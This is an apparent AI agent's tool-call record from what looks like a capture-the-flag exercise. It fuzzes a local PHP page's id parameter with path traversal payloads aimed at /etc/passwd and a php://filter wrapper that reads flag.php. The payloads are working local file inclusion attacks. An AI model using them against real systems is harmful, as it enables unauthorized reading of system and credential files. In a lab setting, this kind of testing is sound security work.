# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-requests":8,"regexp-match":"(root:|flag\\{|attempt|not found|Warning)","url":"http://127.0.0.1:32826/post.php?id={{params(p)}}","variables":{"p":["flag","flag.php","flag.txt","..././..././..././etc/passwd","..\\..\\..\\..\\..\\etc\\passwd","%2e%2e%2f%2e%2e%2fetc%2fpasswd","EternalBlue/../flag","php://filter/convert.base64-encode/resource=flag.php"]}},"identifier":"dotless_bypass"}
```

